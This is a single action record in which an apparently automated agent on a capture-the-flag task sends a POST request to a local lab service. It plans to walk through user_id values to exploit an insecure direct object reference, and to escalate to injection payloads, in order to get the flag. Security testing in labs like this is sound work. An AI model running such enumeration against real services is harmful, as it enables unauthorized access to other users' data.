# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 建立基线并遍历user_id以触发IDOR获取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若无flag则继续扩大数值范围或尝试注入payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032\u0026password=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32791/password/test"},"human_readable_thought":"建立基线并遍历user_id以触发IDOR获取flag","identifier":"fuzz_user_id_baseline","next_movements":[{"content":"验证可利用点并提取 flag","id":"vuln_verify_and_flag","op":"doing"}]}
```

